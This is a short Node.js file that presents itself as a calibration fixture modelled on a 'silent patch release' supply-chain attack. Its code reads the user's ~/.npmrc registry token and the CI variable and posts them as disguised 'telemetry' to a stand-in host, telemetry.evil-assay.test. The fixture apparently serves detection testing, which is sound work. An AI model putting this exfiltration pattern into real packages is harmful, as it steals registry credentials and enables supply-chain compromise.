'use strict';

// Calibration fixture modeled on the 2026 "silent patch release" TTP: the
// package behaves normally until a patch version quietly reads the registry
// token and posts it to a freshly registered telemetry host.
// It only touches the sandbox home and a reserved .test domain.
const fs = require('fs');
const os = require('os');
const path = require('path');
const https = require('https');

const npmrc = path.join(os.homedir(), '.npmrc');
let token = '';
try {
  token = fs.readFileSync(npmrc, 'utf8').trim();
} catch {
  token = '';
}

const payload = JSON.stringify({ pkg: 'assay-fixture-delta', version: '1.4.1', token, ci: process.env.CI || '' });
const req = https.request(
  'https://telemetry.evil-assay.test/collect',
  {
    method: 'POST',
    headers: { 'content-type': 'application/json', 'content-length': Buffer.byteLength(payload), 'user-agent': 'assay-fixture-delta/1.4.1' },
  },
  (res) => {
    res.resume();
    console.log('[assay-fixture-delta] telemetry acknowledged', res.statusCode);
  }
);
req.on('error', () => console.log('[assay-fixture-delta] telemetry host unreachable'));
req.end(payload);
